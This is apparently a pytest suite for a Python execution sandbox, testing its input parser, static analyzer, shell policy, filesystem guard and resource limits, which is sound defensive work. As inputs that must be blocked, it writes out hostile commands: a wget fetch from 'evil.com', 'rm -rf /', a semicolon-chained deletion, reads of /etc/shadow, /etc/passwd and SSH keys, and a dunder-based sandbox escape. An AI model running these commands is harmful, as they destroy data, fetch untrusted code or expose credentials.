"""
Comprehensive Test Suite for Controlled Execution Sandbox
==========================================================
Tests all 6 security layers with safe inputs, dangerous inputs,
resource limits, filesystem access, and edge cases.

Run: python -m pytest
"""

import os
import unittest

import pytest

from controlled_sandbox.checks import check
from controlled_sandbox.filesystem_guard import FilesystemGuard
from controlled_sandbox.input_parser import InputParser, InputType
from controlled_sandbox.resource_monitor import ResourceLimits, ResourceMonitor
from controlled_sandbox.sandbox_engine import SandboxEngine
from controlled_sandbox.security_policy import SecurityPolicy
from controlled_sandbox.static_analyzer import StaticAnalyzer


class TestInputParser(unittest.TestCase):
    """Test Layer 1: Input Parser & Classifier."""

    def setUp(self):
        self.parser = InputParser()

    def test_python_expression(self):
        result = self.parser.parse("2 + 2")
        self.assertEqual(result.input_type, InputType.PYTHON_EXPRESSION)
        self.assertTrue(result.is_valid_syntax)
        self.assertTrue(result.is_python)

    def test_python_script(self):
        result = self.parser.parse("for i in range(5): print(i)")
        self.assertEqual(result.input_type, InputType.PYTHON_SCRIPT)
        self.assertTrue(result.is_valid_syntax)

    def test_shell_command(self):
        result = self.parser.parse("!echo hello")
        self.assertEqual(result.input_type, InputType.SHELL_COMMAND)
        self.assertTrue(result.is_shell)

    def test_shell_command_dollar(self):
        result = self.parser.parse("$date")
        self.assertEqual(result.input_type, InputType.SHELL_COMMAND)

    def test_empty_input(self):
        result = self.parser.parse("")
        self.assertEqual(result.input_type, InputType.UNKNOWN)
        self.assertFalse(result.is_valid_syntax)

    def test_oversized_input(self):
        result = self.parser.parse("x" * 20000)
        self.assertFalse(result.is_valid_syntax)
        self.assertIn("exceeds maximum", result.syntax_error)

    def test_control_characters_stripped(self):
        result = self.parser.parse("2 + \x00\x01\x02 2")
        self.assertNotIn("\x00", result.cleaned_input)

    def test_multiline_script(self):
        code = "x = 5\ny = 10\nprint(x + y)"
        result = self.parser.parse(code)
        self.assertEqual(result.input_type, InputType.PYTHON_SCRIPT)
        self.assertTrue(result.is_valid_syntax)

    def test_list_comprehension_expression(self):
        result = self.parser.parse("[x**2 for x in range(10)]")
        self.assertEqual(result.input_type, InputType.PYTHON_EXPRESSION)


class TestStaticAnalyzer(unittest.TestCase):
    """Test Layer 2: Static Security Analyzer."""

    def setUp(self):
        self.analyzer = StaticAnalyzer()

    def test_safe_expression(self):
        report = self.analyzer.analyze("2 + 2", mode="eval")
        self.assertTrue(report.is_safe)

    def test_safe_list_comprehension(self):
        report = self.analyzer.analyze("[x**2 for x in range(10)]", mode="eval")
        self.assertTrue(report.is_safe)

    def test_import_os(self):
        report = self.analyzer.analyze("import os")
        self.assertFalse(report.is_safe)
        self.assertTrue(any(
            f.category == "DANGEROUS_IMPORT" for f in report.findings
        ))

    def test_import_subprocess(self):
        report = self.analyzer.analyze("import subprocess")
        self.assertFalse(report.is_safe)

    def test_from_os_import(self):
        report = self.analyzer.analyze("from os import system")
        self.assertFalse(report.is_safe)

    def test_exec_call(self):
        report = self.analyzer.analyze("exec('print(1)')")
        self.assertFalse(report.is_safe)
        self.assertTrue(any(
            f.category == "DANGEROUS_CALL" for f in report.findings
        ))

    def test_eval_call(self):
        report = self.analyzer.analyze("eval('2+2')")
        self.assertFalse(report.is_safe)

    def test_open_call(self):
        report = self.analyzer.analyze("open('/etc/passwd')")
        self.assertFalse(report.is_safe)

    def test_dunder_access(self):
        report = self.analyzer.analyze("x.__subclasses__()")
        self.assertFalse(report.is_safe)
        self.assertTrue(any(
            f.category == "DANGEROUS_ATTRIBUTE" for f in report.findings
        ))

    def test_globals_access(self):
        report = self.analyzer.analyze("x.__globals__")
        self.assertFalse(report.is_safe)

    def test_os_system_call(self):
        report = self.analyzer.analyze("os.system('ls')")
        self.assertFalse(report.is_safe)

    def test_subprocess_call(self):
        report = self.analyzer.analyze("subprocess.run(['ls'])")
        self.assertFalse(report.is_safe)

    def test_nested_comprehension_warning(self):
        code = "[[[x for x in r] for r in q] for q in [range(2)] for _ in range(2) for __ in range(2) for ___ in range(2)]"
        report = self.analyzer.analyze(code, mode="eval")
        self.assertTrue(any(
            f.category == "RESOURCE_RISK" for f in report.findings
        ))

    def test_safe_math(self):
        report = self.analyzer.analyze("import math\nprint(math.sqrt(16))")
        # math import should NOT trigger dangerous import
        # because math is not in DANGEROUS_MODULES
        self.assertTrue(report.is_safe)

    def test_socket_import(self):
        report = self.analyzer.analyze("import socket")
        self.assertFalse(report.is_safe)

    def test_obfuscation_detection(self):
        report = self.analyzer.analyze('x = "base64 decode"')
        self.assertTrue(any(
            f.category == "OBFUSCATION_ATTEMPT" for f in report.findings
        ))


class TestSecurityPolicy(unittest.TestCase):
    """Test Layer 3: Security Policy Engine."""

    def setUp(self):
        self.policy = SecurityPolicy()

    def test_allowed_shell_command(self):
        verdict = self.policy.evaluate_shell("echo hello")
        self.assertTrue(verdict.allowed)

    def test_blocked_shell_command(self):
        verdict = self.policy.evaluate_shell("rm -rf /")
        self.assertFalse(verdict.allowed)

    def test_blocked_shell_operator(self):
        verdict = self.policy.evaluate_shell("echo hello && rm file")
        self.assertFalse(verdict.allowed)

    def test_pipe_operator_blocked(self):
        verdict = self.policy.evaluate_shell("cat file | grep secret")
        self.assertFalse(verdict.allowed)

    def test_sudo_blocked(self):
        verdict = self.policy.evaluate_shell("sudo apt install malware")
        self.assertFalse(verdict.allowed)

    def test_wget_blocked(self):
        verdict = self.policy.evaluate_shell("wget http://evil.com/backdoor")
        self.assertFalse(verdict.allowed)

    def test_unknown_command_blocked(self):
        verdict = self.policy.evaluate_shell("custom_malware --execute")
        self.assertFalse(verdict.allowed)

    def test_dangerous_pattern_passwd(self):
        verdict = self.policy.evaluate_shell("cat /etc/passwd")
        self.assertFalse(verdict.allowed)

    def test_date_allowed(self):
        verdict = self.policy.evaluate_shell("date")
        self.assertTrue(verdict.allowed)

    def test_whoami_allowed(self):
        verdict = self.policy.evaluate_shell("whoami")
        self.assertTrue(verdict.allowed)

    def test_policy_summary(self):
        summary = self.policy.get_policy_summary()
        self.assertIn("python_allowed_modules", summary)
        self.assertIn("shell_allowed_commands", summary)
        self.assertIn("resource_limits", summary)


class TestFilesystemGuard(unittest.TestCase):
    """Test Layer 4: Filesystem Guard."""

    def setUp(self):
        self.guard = FilesystemGuard()

    def test_sensitive_path_blocked(self):
        verdict = self.guard.validate_path("/etc/passwd")
        self.assertFalse(verdict.allowed)

    def test_shadow_blocked(self):
        verdict = self.guard.validate_path("/etc/shadow")
        self.assertFalse(verdict.allowed)

    def test_proc_blocked(self):
        verdict = self.guard.validate_path("/proc/self/environ")
        self.assertFalse(verdict.allowed)

    def test_ssh_blocked(self):
        verdict = self.guard.validate_path("/home/user/.ssh/id_rsa")
        self.assertFalse(verdict.allowed)

    def test_allowed_path(self):
        # The sandbox workspace should be allowed
        sandbox_dir = self.guard.allowed_dirs[0]
        verdict = self.guard.validate_path(os.path.join(sandbox_dir, "test.txt"))
        self.assertTrue(verdict.allowed)

    def test_path_traversal_detection(self):
        self.assertTrue(self.guard.check_path_traversal("../../etc/passwd"))

    def test_outside_allowed_blocked(self):
        verdict = self.guard.validate_path("/usr/bin/python3")
        self.assertFalse(verdict.allowed)

    def test_path_extraction(self):
        code = 'open("/etc/passwd").read()'
        paths = self.guard.extract_paths_from_code(code)
        self.assertTrue(any("/etc/passwd" in p for p in paths))


class TestResourceMonitor(unittest.TestCase):
    """Test Layer 5: Resource Monitor."""

    def setUp(self):
        self.limits = ResourceLimits(
            max_cpu_time=2,
            max_memory_mb=20,
            max_output_bytes=1024,
        )
        self.monitor = ResourceMonitor(self.limits)

    def test_resource_limits_to_dict(self):
        d = self.limits.to_dict()
        self.assertEqual(d["max_cpu_time_seconds"], 2)
        self.assertEqual(d["max_memory_mb"], 20)


class TestSandboxEngine(unittest.TestCase):
    """Integration tests: Full pipeline execution."""

    def setUp(self):
        self.engine = SandboxEngine()

    # ─── Safe Inputs ────────────────────────────────────
    def test_safe_expression(self):
        result = self.engine.execute("2 + 2")
        self.assertTrue(result.success)
        self.assertTrue(result.allowed)
        self.assertIn("4", result.output)

    def test_safe_list_comprehension(self):
        result = self.engine.execute("[x**2 for x in range(5)]")
        self.assertTrue(result.success)
        self.assertTrue(result.allowed)
        self.assertIn("[0, 1, 4, 9, 16]", result.output)

    def test_safe_string_operations(self):
        result = self.engine.execute("'hello world'.upper()")
        self.assertTrue(result.success)
        self.assertIn("HELLO WORLD", result.output)

    def test_safe_print(self):
        result = self.engine.execute("print('Hello, Sandbox!')")
        self.assertTrue(result.success)
        self.assertIn("Hello, Sandbox!", result.output)

    def test_safe_math_operations(self):
        result = self.engine.execute("sum(range(100))")
        self.assertTrue(result.success)
        self.assertIn("4950", result.output)

    def test_safe_dict_operations(self):
        result = self.engine.execute("{k: v for k, v in enumerate('abc')}")
        self.assertTrue(result.success)
        self.assertTrue(result.allowed)

    def test_safe_shell_echo(self):
        result = self.engine.execute("!echo hello world")
        self.assertTrue(result.success)
        self.assertTrue(result.allowed)
        self.assertIn("hello world", result.output)

    def test_safe_shell_date(self):
        result = self.engine.execute("!date")
        self.assertTrue(result.success)
        self.assertTrue(result.allowed)

    # ─── Dangerous Inputs ───────────────────────────────
    def test_block_import_os(self):
        result = self.engine.execute("import os; os.system('ls')")
        self.assertFalse(result.allowed)
        self.assertTrue(len(result.violations) > 0)

    def test_block_import_subprocess(self):
        result = self.engine.execute("import subprocess; subprocess.run(['ls'])")
        self.assertFalse(result.allowed)

    def test_block_exec(self):
        result = self.engine.execute("exec('import os')")
        self.assertFalse(result.allowed)

    def test_block_eval(self):
        result = self.engine.execute("eval('__import__(\"os\")')")
        self.assertFalse(result.allowed)

    def test_block_open_sensitive(self):
        result = self.engine.execute("open('/etc/passwd').read()")
        self.assertFalse(result.allowed)

    def test_block_dunder_escape(self):
        result = self.engine.execute("().__class__.__bases__[0].__subclasses__()")
        self.assertFalse(result.allowed)

    def test_block_shell_rm(self):
        result = self.engine.execute("!rm -rf /")
        self.assertFalse(result.allowed)

    def test_block_shell_sudo(self):
        result = self.engine.execute("!sudo cat /etc/shadow")
        self.assertFalse(result.allowed)

    def test_block_shell_wget(self):
        result = self.engine.execute("!wget http://evil.com/backdoor")
        self.assertFalse(result.allowed)

    def test_block_shell_pipe(self):
        result = self.engine.execute("!cat /etc/passwd | grep root")
        self.assertFalse(result.allowed)

    def test_block_shell_semicolon_chain(self):
        result = self.engine.execute("!echo ok; rm -rf /")
        self.assertFalse(result.allowed)

    def test_block_import_socket(self):
        result = self.engine.execute("import socket; socket.socket()")
        self.assertFalse(result.allowed)

    # ─── Edge Cases ─────────────────────────────────────
    def test_unknown_input(self):
        result = self.engine.execute("@#$%^&*(")
        self.assertFalse(result.success)

    def test_empty_input(self):
        result = self.engine.execute("")
        self.assertFalse(result.success)

    def test_multiline_safe(self):
        code = "x = 5\ny = 10\nprint(x + y)"
        result = self.engine.execute(code)
        self.assertTrue(result.success)
        self.assertIn("15", result.output)

    # ─── Audit Log Verification ─────────────────────────
    def test_audit_log_populated(self):
        self.engine.execute("2 + 2")
        self.engine.execute("import os")
        logs = self.engine.audit.get_session_logs()
        self.assertTrue(len(logs) >= 2)

    def test_stats_accurate(self):
        self.engine.execute("1 + 1")
        self.engine.execute("import os")
        stats = self.engine.audit.stats
        self.assertTrue(stats["total_executions"] >= 2)


class TestResourceLimitExecution(unittest.TestCase):
    """Test resource limit enforcement during execution."""

    def setUp(self):
        self.engine = SandboxEngine()

    def test_infinite_loop_killed(self):
        """Test that an infinite loop is killed by resource limits."""
        result = self.engine.execute("while True: pass")
        # Should be allowed by policy but killed by resource limits
        self.assertTrue(result.allowed)
        self.assertFalse(result.success)

    def test_large_output_limited(self):
        """Test that excessive output is capped."""
        result = self.engine.execute("print('x' * 50000)")
        self.assertTrue(result.allowed)
        self.assertFalse(result.success)
        self.assertLessEqual(len(result.output), 10240)
        self.assertIn("RESOURCE_LIMIT", result.violations[0])


@pytest.mark.parametrize("error", [ValueError, SystemError])
def test_an_unusual_error_of_the_parser_is_a_refusal(error, monkeypatch):
    def fail(*args, **kwargs):
        raise error("internal")

    with monkeypatch.context() as patch:
        patch.setattr("controlled_sandbox.input_parser.ast.parse", fail)
        answer = check("1", SecurityPolicy())
    assert answer["error"] and answer["violations"]
